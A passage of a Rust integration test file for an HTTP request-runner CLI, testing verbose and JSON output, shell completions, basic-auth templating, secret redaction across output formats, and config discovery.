        human.contains("Summary: 1 passed, 0 failed, 1 total\n"),
        "{human}"
    );
    assert!(!human.contains(secret), "{human}");
    assert!(!stderr(&out).contains(secret));

    dir.write("utf8.http", &format!("GET {base}/utf8\n"));
    let out = suzi(
        dir.path(),
        &["run", "utf8.http", "--verbose", "--body-limit", "4"],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let human = stdout(&out);
    assert!(human.contains("\n  aé\n"), "{human}");
    assert!(!human.contains("aéé"), "{human}");

    let plain = suzi_with_env(dir.path(), &["run", "echo.http", "--dry-run"], &env);
    let verbose = suzi_with_env(
        dir.path(),
        &["run", "echo.http", "--dry-run", "--verbose"],
        &env,
    );
    assert_eq!(plain.status.code(), Some(0), "stderr: {}", stderr(&plain));
    assert_eq!(
        verbose.status.code(),
        Some(0),
        "stderr: {}",
        stderr(&verbose)
    );
    assert_eq!(stdout(&plain), stdout(&verbose));
    assert!(
        !stdout(&verbose).contains("  status:"),
        "{}",
        stdout(&verbose)
    );
}

#[test]
fn verbose_failed_assertions_stay_visible_and_json_ignores_verbose() {
    let dir = TestDir::new("verbose-fail-json");
    let server = TestServer::start();
    dir.write(
        "fail.http",
        &format!(
            "# @name expect-fail\n# @assert status == 201\nGET {}/status/200\n",
            server.base()
        ),
    );

    let out = suzi(dir.path(), &["run", "fail.http"]);
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let plain = stdout(&out);
    assert!(plain.starts_with("FAIL  expect-fail  200  "), "{plain}");
    assert!(plain.contains("  status == 201 (actual: 200)\n"), "{plain}");
    assert!(!plain.contains("  status: 200"), "{plain}");

    let out = suzi(dir.path(), &["run", "fail.http", "--verbose"]);
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let human = stdout(&out);
    assert!(human.starts_with("FAIL  expect-fail  200  "), "{human}");
    assert!(human.contains("  status == 201 (actual: 200)\n"), "{human}");
    assert!(human.contains("  status: 200\n"), "{human}");
    assert!(
        human.contains("  content-type: application/json\n"),
        "{human}"
    );
    assert!(human.contains("\n  {\"code\":200}\n"), "{human}");
    assert!(
        human.contains("Summary: 0 passed, 1 failed, 1 total\n"),
        "{human}"
    );

    let out = suzi(dir.path(), &["run", "fail.http", "--verbose", "--json"]);
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let value = json(&out);
    assert_eq!(value["results"][0]["status"], 200);
    assert_eq!(value["results"][0]["assertions"][0]["passed"], false);
    assert_eq!(value["results"][0]["response"]["body"], "{\"code\":200}");
    assert_eq!(value["summary"]["failed"], 1);
    assert!(!stdout(&out).contains("Summary:"));
    assert!(!stdout(&out).contains("  status: 200"));
}

#[test]
fn completions_generate_scripts_and_usage_errors() {
    let dir = TestDir::new("completions");
    for shell in ["bash", "zsh", "fish", "powershell", "elvish"] {
        let out = suzi(dir.path(), &["completions", shell]);
        assert_eq!(out.status.code(), Some(0), "{shell}: {}", stderr(&out));
        assert_eq!(stderr(&out), "", "{shell}");
        let script = stdout(&out);
        for token in [
            "suzi",
            "run",
            "list",
            "secret",
            "session",
            "skill",
            "mcp",
            "ui",
            "completions",
        ] {
            assert!(script.contains(token), "{shell} script missing {token}");
        }
        let flags: &[&str] = if shell == "fish" {
            &["dry-run", "json", "fail-fast", "timeout", "cacert"]
        } else {
            &[
                "--dry-run",
                "--json",
                "--fail-fast",
                "--timeout",
                "--cacert",
            ]
        };
        for flag in flags {
            assert!(script.contains(flag), "{shell} script missing {flag}");
        }
    }

    let out = suzi(dir.path(), &["completions"]);
    assert_eq!(out.status.code(), Some(2));
    assert_eq!(stdout(&out), "");
    let err = stderr(&out);
    assert!(err.contains("<SHELL>"), "stderr was: {err}");

    let out = suzi(dir.path(), &["completions", "tcsh"]);
    assert_eq!(out.status.code(), Some(2));
    assert_eq!(stdout(&out), "");
    let err = stderr(&out);
    assert!(err.contains("invalid value 'tcsh'"), "stderr was: {err}");

    assert!(fs::read_dir(dir.path()).unwrap().next().is_none());
}

#[test]
fn basic_auth_templates_transforms_and_redaction_across_outputs() {
    let dir = TestDir::new("auth-transforms-redact");
    let server = TestServer::start();
    let base = server.base();
    let user = "alice-user-109";
    let pass = "pa ss-w?rd&=1\"09";
    let envs = [
        ("SUZI_SECRET_AUTH_USER_109", user),
        ("SUZI_SECRET_AUTH_PASS_109", pass),
    ];
    let urlencode = |value: &str| -> String {
        value
            .bytes()
            .map(|byte| {
                if byte.is_ascii_alphanumeric() || matches!(byte, b'-' | b'_' | b'.' | b'~') {
                    (byte as char).to_string()
                } else {
                    format!("%{byte:02X}")
                }
            })
            .collect()
    };
    let quoted_pass = serde_json::to_string(pass).unwrap();
    let json_pass = &quoted_pass[1..quoted_pass.len() - 1];
    let urlencoded_user = urlencode(user);
    let encoded_user = STANDARD.encode(urlencoded_user.as_bytes());
    let encoded_pass = STANDARD.encode(json_pass.as_bytes());
    let body_value = urlencode(pass);
    let token = STANDARD.encode(format!("{user}:{pass}"));
    let file = r#"# @name echo
# @auth basic user={{secret:AUTH_USER_109}} password={{secret:AUTH_PASS_109}}
# @assert status == 200
# @assert header x-echo-custom == nope
POST %BASE%/redact-echo?u={{base64:{{urlencode:{{secret:AUTH_USER_109}}}}}}&p={{base64:{{json:{{secret:AUTH_PASS_109}}}}}}
X-Custom: {{base64:{{json:{{secret:AUTH_PASS_109}}}}}}
Content-Type: text/plain

body={{urlencode:{{secret:AUTH_PASS_109}}}}
"#
    .replace("%BASE%", &base);
    dir.write("echo.http", &file);

    let out = suzi_with_env(
        dir.path(),
        &["run", "echo.http", "--verbose", "--junit", "report.xml"],
        &envs,
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let human = stdout(&out);
    assert!(human.contains("FAIL  echo  200"), "{human}");
    assert!(human.contains("***"), "{human}");
    assert!(human.contains("(actual: ***)"), "{human}");
    let xml = fs::read_to_string(dir.path().join("report.xml")).unwrap();
    assert!(xml.contains("x-echo-custom"), "{xml}");
    assert!(xml.contains("***"), "{xml}");
    let leaks = vec![
        user,
        pass,
        token.as_str(),
        urlencoded_user.as_str(),
        body_value.as_str(),
        json_pass,
        encoded_user.as_str(),
        encoded_pass.as_str(),
    ];
    assert_no_leaks(&out, &leaks, "human");
    assert!(!xml.contains(user), "junit leaked user: {xml}");
    assert!(!xml.contains(pass), "junit leaked password: {xml}");
    assert!(!xml.contains(&token), "junit leaked token: {xml}");
    assert!(!xml.contains(&encoded_user), "junit leaked user: {xml}");
    assert!(!xml.contains(&encoded_pass), "junit leaked password: {xml}");

    assert_eq!(server.request_count(), 1);
    let requests = server.requests();
    let recorded = &requests[0];
    assert_eq!(
        recorded.headers.get("authorization").map(String::as_str),
        Some(format!("Basic {token}").as_str())
    );
    assert_eq!(
        recorded.headers.get("x-custom").map(String::as_str),
        Some(encoded_pass.as_str())
    );
    assert_eq!(recorded.body, format!("body={body_value}"));
    assert!(recorded.target.contains("u="), "{}", recorded.target);
    assert!(recorded.target.contains("p="), "{}", recorded.target);

    let out = suzi_with_env(
        dir.path(),
        &["run", "echo.http", "--json", "--junit", "report-json.xml"],
        &envs,
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc: Value = serde_json::from_str(&stdout(&out)).unwrap();
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 1, "passed": 0, "failed": 1})
    );
    let result = &doc["results"][0];
    assert_eq!(result["status"], 200);
    let url = result["url"].as_str().unwrap();
    assert!(url.contains("u=***"), "{url}");
    assert!(url.contains("p=***"), "{url}");
    assert_eq!(result["assertions"][0]["passed"], true);
    assert_eq!(result["assertions"][1]["passed"], false);
    assert_eq!(result["assertions"][1]["actual"], "***");
    assert_eq!(result["response"]["headers"]["x-echo-custom"], "***");
    assert!(result["response"]["body"].as_str().unwrap().contains("***"));
    assert_no_leaks(&out, &leaks, "json");
    let xml = fs::read_to_string(dir.path().join("report-json.xml")).unwrap();
    assert!(xml.contains("***"), "{xml}");
    for leak in &leaks {
        assert!(!xml.contains(leak), "junit leaked {leak:?}: {xml}");
    }

    let out = suzi_with_env(dir.path(), &["run", "echo.http", "--dry-run"], &envs);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let dry = stdout(&out);
    assert!(dry.contains("DRY-RUN  echo"), "{dry}");
    assert!(dry.contains("u=***"), "{dry}");
    assert!(dry.contains("p=***"), "{dry}");
    assert!(dry.contains("X-Custom: ***"), "{dry}");
    assert!(dry.contains("body=***"), "{dry}");
    assert!(!dry.contains("Authorization"), "{dry}");
    assert_no_leaks(&out, &leaks, "dry-run");
    assert_eq!(server.request_count(), 2);
}

#[test]
fn basic_auth_capture_chain_and_transform_credentials_are_redacted() {
    let dir = TestDir::new("auth-capture-chain");
    let server = TestServer::start();
    let base = server.base();
    let password = "capture-pass-109";
    let captured = "tok-secret-9f3a";
    let encoded_password = STANDARD.encode(password);
    let token = STANDARD.encode(format!("{captured}:{encoded_password}"));
    dir.write(
        "capture.http",
        &format!(
            "\
# @name login
# @capture token = jsonpath $.access_token
GET {base}/login

###
# @name echo
# @auth basic user={{{{token}}}} password={{{{base64:{{{{secret:AUTH_CAPTURE_PASS_109}}}}}}}}
# @assert status == 200
POST {base}/redact-echo
Content-Type: text/plain

ok
"
        ),
    );
    let envs = [("SUZI_SECRET_AUTH_CAPTURE_PASS_109", password)];
    let out = suzi_with_env(dir.path(), &["run", "capture.http", "--json"], &envs);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc: Value = serde_json::from_str(&stdout(&out)).unwrap();
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 2, "passed": 2, "failed": 0})
    );
    let recorded = server.requests();
    assert_eq!(recorded.len(), 2);
    assert_eq!(
        recorded[1].headers.get("authorization").map(String::as_str),
        Some(format!("Basic {token}").as_str())
    );
    let leaks = vec![
        password,
        captured,
        encoded_password.as_str(),
        token.as_str(),
    ];
    assert_no_leaks(&out, &leaks, "capture-chain");
}

#[test]
fn basic_auth_explicit_authorization_header_wins_case_insensitively() {
    let dir = TestDir::new("auth-precedence");
    let server = TestServer::start();
    let base = server.base();
    let explicit = "explicit-token-109";
    dir.write(
        "explicit.http",
        &format!(
            "\
# @auth basic user={{{{secret:AUTH_MISSING_USER_109}}}} password={{{{secret:AUTH_MISSING_PASS_109}}}}
POST {base}/redact-echo
authorization: Bearer {{{{secret:EXPLICIT_TOK_109}}}}
Content-Type: text/plain

hello
"
        ),
    );
    let envs = [("SUZI_SECRET_EXPLICIT_TOK_109", explicit)];
    let out = suzi_with_env(dir.path(), &["run", "explicit.http", "--json"], &envs);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let recorded = server.requests();
    assert_eq!(recorded.len(), 1);
    assert_eq!(
        recorded[0].headers.get("authorization").map(String::as_str),
        Some(format!("Bearer {explicit}").as_str())
    );
    assert!(
        !recorded[0]
            .headers
            .get("authorization")
            .unwrap()
            .contains("Basic")
    );
    assert_no_leaks(&out, &[explicit], "explicit-auth");
    let text = stdout(&out);
    assert!(!text.contains("AUTH_MISSING_USER_109"), "{text}");
    assert!(!text.contains("AUTH_MISSING_PASS_109"), "{text}");
    assert!(!text.contains("SUZI_SECRET_AUTH_MISSING"), "{text}");
}

#[test]
fn basic_auth_missing_secret_fails_before_sending_and_names_variable() {
    let dir = TestDir::new("auth-missing");
    let server = TestServer::start();
    let base = server.base();
    let resolved_user = "secret-user-value-109";
    dir.write(
        "missing.http",
        &format!(
            "\
# @name missing
# @auth basic user={{{{secret:AUTH_RESOLVED_USER_109}}}} password={{{{secret:AUTH_MISSING_PASS_109}}}}
POST {base}/redact-echo

"
        ),
    );
    let envs = [("SUZI_SECRET_AUTH_RESOLVED_USER_109", resolved_user)];
    let out = suzi_with_env(dir.path(), &["run", "missing.http", "--json"], &envs);
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc: Value = serde_json::from_str(&stdout(&out)).unwrap();
    let result = &doc["results"][0];
    assert_eq!(result["status"], Value::Null);
    assert!(result.get("response").is_none(), "{result}");
    let error = result["error"].as_str().unwrap();
    assert!(
        error.contains("missing secret `AUTH_MISSING_PASS_109`"),
        "{error}"
    );
    assert!(
        error.contains("SUZI_SECRET_AUTH_MISSING_PASS_109"),
        "{error}"
    );
    assert!(!error.contains(resolved_user), "{error}");
    assert_no_leaks(&out, &[resolved_user], "missing-secret");
    assert_eq!(server.request_count(), 0);

    let out = suzi_with_env(dir.path(), &["run", "missing.http", "--verbose"], &envs);
    assert_eq!(out.status.code(), Some(1));
    let human = stdout(&out);
    assert!(human.contains("FAIL  missing"), "{human}");
    assert!(
        human.contains("SUZI_SECRET_AUTH_MISSING_PASS_109"),
        "{human}"
    );
    assert_no_leaks(&out, &[resolved_user], "missing-secret-human");
    assert_eq!(server.request_count(), 0);

    dir.write(
        "missing-var.http",
        &format!(
            "\
# @auth basic user={{{{AUTH_MISSING_VAR_109}}}} password=literal
POST {base}/redact-echo

"
        ),
    );
    let out = suzi(dir.path(), &["run", "missing-var.http", "--json"]);
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc: Value = serde_json::from_str(&stdout(&out)).unwrap();
    let error = doc["results"][0]["error"].as_str().unwrap();
    assert!(
        error.contains("missing variable `AUTH_MISSING_VAR_109`"),
        "{error}"
    );
    assert_eq!(server.request_count(), 0);
}

#[test]
fn basic_auth_recorded_fixtures_and_dry_run_replay_are_secret_safe() {
    let dir = TestDir::new("auth-record-replay");
    let server = TestServer::start();
    let base = server.base();
    let secret = "auth-fixture-secret-109";
    let token = STANDARD.encode(format!("alice:{secret}"));
    dir.write(
        "auth.http",
        &format!(
            "\
# @name echo
# @auth basic user=alice password={{{{secret:AUTH_FIXTURE_PASS_109}}}}
# @assert status == 200
POST {base}/redact-echo
X-Custom: alice
Content-Type: text/plain

hello
"
        ),
    );
    let envs = [("SUZI_SECRET_AUTH_FIXTURE_PASS_109", secret)];
    let out = suzi_with_env(
        dir.path(),
        &["run", "auth.http", "--record", "fixtures", "--json"],
        &envs,
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let recorded = server.requests();
    assert_eq!(recorded.len(), 1);
    assert_eq!(
        recorded[0].headers.get("authorization").map(String::as_str),
        Some(format!("Basic {token}").as_str())
    );
    assert_eq!(
        recorded[0].headers.get("x-custom").map(String::as_str),
        Some("alice")
    );
    let leaks = vec![secret, "alice", token.as_str()];
    assert_no_leaks(&out, &leaks, "record");
    let doc: Value = serde_json::from_str(&stdout(&out)).unwrap();
    assert!(
        doc["results"][0]["response"]["body"]
            .as_str()
            .unwrap()
            .contains("***")
    );
    assert_eq!(
        doc["results"][0]["response"]["headers"]["x-echo-custom"],
        "***"
    );

    let fixture_dir = dir.path().join("fixtures");
    let mut fixture_text = String::new();
    let mut fixture_count = 0;
    for entry in fs::read_dir(&fixture_dir).unwrap() {
        let entry = entry.unwrap();
        fixture_count += 1;
        fixture_text.push_str(&fs::read_to_string(entry.path()).unwrap());
    }
    assert_eq!(fixture_count, 1);
    for leak in &leaks {
        assert!(
            !fixture_text.contains(leak),
            "fixture leaked {leak:?}: {fixture_text}"
        );
    }
    let fixture: Value = serde_json::from_str(&fixture_text).unwrap();
    let user = fixture["headers"]["x-echo-custom"].as_str().unwrap();
    assert!(user.starts_with("REDACTED"), "{fixture}");
    assert!(fixture["body"].as_str().unwrap().contains(user));

    let out = suzi(
        dir.path(),
        &["run", "auth.http", "--replay", "fixtures", "--json"],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc: Value = serde_json::from_str(&stdout(&out)).unwrap();
    assert!(
        doc["results"][0]["response"]["body"]
            .as_str()
            .unwrap()
            .contains("***")
    );
    assert_eq!(
        doc["results"][0]["response"]["headers"]["x-echo-custom"],
        "***"
    );
    assert_no_leaks(&out, &leaks, "replay");
    assert_eq!(server.request_count(), 1);

    // Dry runs still scan resolved `@auth` values for redaction, so repeated literals are hidden.
    let out = suzi(dir.path(), &["run", "auth.http", "--dry-run", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc: Value = serde_json::from_str(&stdout(&out)).unwrap();
    assert_eq!(doc["results"][0]["status"], Value::Null);
    assert!(doc["results"][0].get("response").is_none(), "{doc}");
    assert!(doc["results"][0].get("dry_run_request").is_none(), "{doc}");
    assert_eq!(
        doc["results"][0]["request"]["headers"],
        serde_json::json!({"x-custom": "***", "content-type": "text/plain"}),
        "{doc}"
    );
    assert_no_leaks(&out, &leaks, "dry-run-json");

    let out = suzi(dir.path(), &["run", "auth.http", "--dry-run"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let text = stdout(&out);
    assert!(
        !text.to_ascii_lowercase().contains("authorization"),
        "{text}"
    );
    assert_no_leaks(&out, &leaks, "dry-run-human");
    assert_eq!(server.request_count(), 1);
}

#[test]
fn auth_and_transform_errors_are_reported_before_sending() {
    let dir = TestDir::new("auth-errors");
    let server = TestServer::start();
    let base = server.base();

    dir.write(
        "duplicate.http",
        &format!(
            "\
# @auth basic user=a password=b
# @auth basic user=a password=b
GET {base}/redact-echo
"
        ),
    );
    let out = suzi(dir.path(), &["run", "duplicate.http"]);
    assert_eq!(out.status.code(), Some(2), "stderr: {}", stderr(&out));
    let err = stderr(&out);
    assert!(err.contains("duplicate @auth directive"), "{err}");
    assert!(err.contains("duplicate.http:2:"), "{err}");
    assert_eq!(server.request_count(), 0);

    dir.write(
        "malformed.http",
        &format!(
            "\
# @auth digest user=a password=b
GET {base}/redact-echo
"
        ),
    );
    let out = suzi(dir.path(), &["run", "malformed.http"]);
    assert_eq!(out.status.code(), Some(2), "stderr: {}", stderr(&out));
    let err = stderr(&out);
    assert!(err.contains("malformed @auth directive"), "{err}");
    assert!(err.contains("malformed.http:1:"), "{err}");
    assert_eq!(server.request_count(), 0);

    let secret = "raw-transform-secret-109";
    dir.write(
        "unknown-transform.http",
        &format!(
            "\
GET {base}/redact-echo?t={{{{bogus:{{{{secret:TRANSFORM_TOKEN_109}}}}}}}}
"
        ),
    );
    let envs = [("SUZI_SECRET_TRANSFORM_TOKEN_109", secret)];
    let out = suzi_with_env(
        dir.path(),
        &["run", "unknown-transform.http", "--json"],
        &envs,
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc: Value = serde_json::from_str(&stdout(&out)).unwrap();
    let error = doc["results"][0]["error"].as_str().unwrap();
    assert!(
        error.contains("unknown template transform `bogus`"),
        "{error}"
    );
    assert_no_leaks(&out, &[secret], "unknown-transform");
    assert_eq!(server.request_count(), 0);

    dir.write(
        "malformed-transform.http",
        &format!(
            "\
GET {base}/redact-echo?t={{{{base64}}}}
"
        ),
    );
    let out = suzi(dir.path(), &["run", "malformed-transform.http", "--json"]);
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc: Value = serde_json::from_str(&stdout(&out)).unwrap();
    let error = doc["results"][0]["error"].as_str().unwrap();
    assert!(
        error.contains("malformed template transform `{{base64}}`"),
        "{error}"
    );
    assert_eq!(server.request_count(), 0);
}

#[test]
fn unclosed_nested_template_fails_before_request_without_leaking() {
    let dir = TestDir::new("unclosed-template");
    let secret = "raw-unclosed-template-secret-109";
    let envs = [("SUZI_SECRET_UNCLOSED_TOKEN_109", secret)];
    for (file, source) in [
        (
            "unclosed.http",
            "GET https://example.test/?q={{base64:{{secret:UNCLOSED_TOKEN_109}}",
        ),
        (
            "unclosed-auth.http",
            "# @auth basic user={{base64:{{secret:UNCLOSED_TOKEN_109}} password=x\nGET https://example.test/auth",
        ),
    ] {
        dir.write(file, source);
        let out = suzi_with_env(dir.path(), &["run", file, "--json"], &envs);
        assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
        let doc: Value = serde_json::from_str(&stdout(&out)).unwrap();
        let error = doc["results"][0]["error"].as_str().unwrap();
        assert!(
            error.contains("malformed template: unclosed `{{`"),
            "{error}"
        );
        assert_no_leaks(&out, &[secret], "unclosed-template");
    }
}

#[test]
fn basic_auth_detailed_list_metadata_is_masked() {
    let dir = TestDir::new("auth-detail");
    dir.write(
        "detail.http",
        "\
# @name auth-detail
# @auth basic user={{secret:AUTH_USER_109}} password={{secret:AUTH_PASS_109}}
GET https://example.test/profile
",
    );
    let out = suzi(dir.path(), &["list", "detail.http", "--detailed", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc: Value = serde_json::from_str(&stdout(&out)).unwrap();
    let detail = &doc[0];
    assert_eq!(
        detail["auth"],
        serde_json::json!({"scheme": "basic", "user": "***", "password": "***"})
    );
    let required = detail["required_variables"].as_array().unwrap();
    assert!(
        required
            .iter()
            .any(|v| v["name"] == "AUTH_USER_109" && v["secret"] == true)
    );
    assert!(
        required
            .iter()
            .any(|v| v["name"] == "AUTH_PASS_109" && v["secret"] == true)
    );
}

#[test]
fn env_list_and_config_show_are_redacted_and_report_effective_settings() {
    let dir = TestDir::new("env-config-show");
    dir.write(
        "suzi.toml",
        r#"[defaults]
timeout_secs = 45
body_limit = 2048
session = "cfg-session"
env_file = ".env.default"
cacert = "ca.pem"
client_cert = "client.pem"
client_key = "client.key"

[secrets]
backend = "file"

[environments.prod]
base_url = "http://prod-env-value.example"

[environments.dev]
env_file = ".env.dev"
base_url = "http://dev-env-value.example"
plain_note = "plain-env-marker-91"
"#,
    );

    let out = suzi(dir.path(), &["env", "list", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc: Value = serde_json::from_str(&stdout(&out)).unwrap();
    assert_eq!(doc, serde_json::json!({"environments": ["dev", "prod"]}));
    assert!(!stdout(&out).contains("dev-env-value"));
    assert!(!stderr(&out).contains("dev-env-value"));

    let out = suzi(dir.path(), &["env", "list"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(stdout(&out), "dev\nprod\n");

    let out = suzi(dir.path(), &["config", "show", "--json", "--env", "dev"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc: Value = serde_json::from_str(&stdout(&out)).unwrap();
    assert_eq!(
        doc,
        serde_json::json!({
            "config": "suzi.toml",
            "discovered": false,
            "env": "dev",
            "settings": {
                "timeout_secs": 45,
                "body_limit": 2048,
                "session": "cfg-session",
                "env_file": ".env.dev",
                "cacert": "ca.pem",
                "client_cert": "client.pem",
                "client_key": "client.key",
                "secret_backend": "file",
                "secret_commands": {},
                "secret_hosts": {},
                "policy": {
                    "allow_hosts": null,
                    "read_only": false
                },
                "env_vars": {"base_url": "***", "plain_note": "***"},
                "redaction": {
                    "keys": [],
                    "headers": [],
                    "variables": [],
                    "packs": [],
                    "rules": [],
                    "allow": []
                }
            }
        })
    );
    for rendered in [stdout(&out), stderr(&out)] {
        assert!(!rendered.contains("dev-env-value"), "{rendered}");
        assert!(!rendered.contains("plain-env-marker-91"), "{rendered}");
    }

    let out = suzi(dir.path(), &["config", "show", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc: Value = serde_json::from_str(&stdout(&out)).unwrap();
    assert_eq!(doc["env"], Value::Null);
    assert_eq!(doc["settings"]["env_vars"], serde_json::json!({}));
    assert_eq!(doc["settings"]["timeout_secs"], 45);
    assert_eq!(doc["settings"]["body_limit"], 2048);

    let out = suzi(dir.path(), &["config", "show", "--env", "dev"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let human = stdout(&out);
    assert!(human.contains("config: suzi.toml"), "{human}");
    assert!(human.contains("discovered: false"), "{human}");
    assert!(human.contains("env: dev"), "{human}");
    assert!(human.contains("timeout_secs: 45"), "{human}");
    assert!(human.contains("  base_url: ***"), "{human}");
    assert!(!human.contains("dev-env-value"), "{human}");
    assert!(!human.contains("plain-env-marker-91"), "{human}");

    dir.write("bad.toml", "[defaults]\ntimeout_secs = 0\n");
    for args in [
        vec!["env", "list", "--json", "--config", "bad.toml"],
        vec!["config", "show", "--json", "--config", "bad.toml"],
    ] {
        let out = suzi(dir.path(), &args);
        assert_eq!(out.status.code(), Some(2), "{:?}", args);
        assert!(stdout(&out).is_empty(), "{:?}: {}", args, stdout(&out));
        let err = stderr(&out);
        assert!(err.contains("config `bad.toml`"), "{err}");
        assert!(err.contains("timeout_secs must be greater than 0"), "{err}");
    }

    let out = suzi(
        dir.path(),
        &["config", "show", "--json", "--env", "missing"],
    );
    assert_eq!(out.status.code(), Some(2));
    assert!(stderr(&out).contains("unknown environment `missing`"));
}

#[test]
fn config_discovery_is_opt_in_closest_wins_and_stops_at_git_boundary() {
    let dir = TestDir::new("discovery-upward");
    dir.write(
        "repo/suzi.toml",
        r#"[environments.dev]
base_url = "http://parent-config.invalid"
"#,
    );
    dir.write("repo/.git/HEAD", "ref: refs/heads/main\n");
    dir.write("repo/service/request.http", "GET {{base_url}}/ping\n");
    let service = dir.path().join("repo/service");

    let out = suzi(
        &service,
        &["run", "request.http", "--dry-run", "--env", "dev"],
    );
    assert_eq!(out.status.code(), Some(2), "stderr: {}", stderr(&out));
    assert!(stdout(&out).is_empty(), "{}", stdout(&out));
    assert!(stderr(&out).contains("unknown environment `dev`"));
    assert!(!stderr(&out).contains("parent-config.invalid"));

    let out = suzi(
        &service,
        &[
            "run",
            "request.http",
            "--dry-run",
            "--env",
            "dev",
            "--discover-config",
        ],
    );
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    assert!(stdout(&out).contains("http://parent-config.invalid/ping"));

    let out = suzi(
        &service,
        &[
            "config",
            "show",
            "--json",
            "--env",
            "dev",
            "--discover-config",
        ],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc: Value = serde_json::from_str(&stdout(&out)).unwrap();
    let config_path = doc["config"].as_str().unwrap().replace('\\', "/");
    assert!(
        config_path.ends_with("/repo/suzi.toml"),
        "unexpected config path: {config_path}"
    );
    assert_eq!(doc["discovered"], true);
    assert_eq!(
        doc["settings"]["env_vars"],
        serde_json::json!({"base_url": "***"})
    );
    assert!(!stdout(&out).contains("parent-config.invalid"));

    let out = suzi(&service, &["env", "list", "--json", "--discover-config"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc: Value = serde_json::from_str(&stdout(&out)).unwrap();
    assert_eq!(doc, serde_json::json!({"environments": ["dev"]}));

    dir.write(
        "repo/service/suzi.toml",
        r#"[environments.dev]
base_url = "http://closest-config.invalid"
"#,
    );
    let out = suzi(
        &service,
        &[
            "config",
            "show",
            "--json",
            "--env",
            "dev",
            "--discover-config",
        ],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc: Value = serde_json::from_str(&stdout(&out)).unwrap();
    assert_eq!(doc["config"], "suzi.toml");
    assert_eq!(doc["discovered"], false);

    dir.write(
        "repo/explicit.toml",
        r#"[environments.dev]
base_url = "http://explicit-config.invalid"
"#,
    );
    let out = suzi(
        &service,
        &[
            "config",
            "show",
            "--json",
            "--env",
            "dev",
            "--discover-config",
            "--config",
            "../explicit.toml",
        ],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc: Value = serde_json::from_str(&stdout(&out)).unwrap();
    assert_eq!(doc["config"], "../explicit.toml");
    assert_eq!(doc["discovered"], false);
    assert_eq!(
        doc["settings"]["env_vars"],
        serde_json::json!({"base_url": "***"})
    );
    let out = suzi(
        &service,
        &[
            "run",
            "request.http",
            "--dry-run",
            "--env",
            "dev",
            "--discover-config",
            "--config",
            "../explicit.toml",
        ],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert!(stdout(&out).contains("http://explicit-config.invalid/ping"));

    dir.write(
        "outer/suzi.toml",
        r#"[environments.dev]
base_url = "http://above-git.invalid"
"#,
    );
    dir.write("outer/inner/.git/HEAD", "ref: refs/heads/main\n");
    dir.write(
        "outer/inner/service/request.http",
        "GET {{base_url}}/ping\n",
    );
    let inner_service = dir.path().join("outer/inner/service");
    let out = suzi(
        &inner_service,
        &[
            "run",
            "request.http",
            "--dry-run",
            "--env",
            "dev",
            "--discover-config",
        ],
    );
    assert_eq!(out.status.code(), Some(2), "stderr: {}", stderr(&out));
    assert!(stdout(&out).is_empty(), "{}", stdout(&out));
    assert!(stderr(&out).contains("unknown environment `dev`"));
    assert!(!stderr(&out).contains("above-git.invalid"));

    dir.write("badrepo/suzi.toml", "[defaults]\nunknown_setting = true\n");
    dir.write(
        "badrepo/service/request.http",
        "GET http://example.invalid/\n",
    );
    let bad_service = dir.path().join("badrepo/service");
    let out = suzi(&bad_service, &["config", "show", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(
        serde_json::from_str::<Value>(&stdout(&out)).unwrap()["config"],
        Value::Null
    );
    let out = suzi(
        &bad_service,
        &["config", "show", "--json", "--discover-config"],
    );
    assert_eq!(out.status.code(), Some(2));
    assert!(stdout(&out).is_empty(), "{}", stdout(&out));
    let err = stderr(&out);
    assert!(err.contains("failed to parse config"), "{err}");
    assert!(err.contains("badrepo/suzi.toml"), "{err}");
    assert!(err.contains("unknown field"), "{err}");
}

#[test]
fn mcp_discovery_tools_return_names_only_and_redact_values() {
    let dir = TestDir::new("mcp-discovery");
    dir.write(
        "suzi.toml",
        r#"[defaults]
timeout_secs = 33

[secrets]
backend = "file"

[environments.qa]
base_url = "http://mcp-env-only.example"

[environments.dev]
base_url = "http://mcp-dev-only.example"
"#,
    );
    dir.write(
        ".suzi/secrets.local.toml",
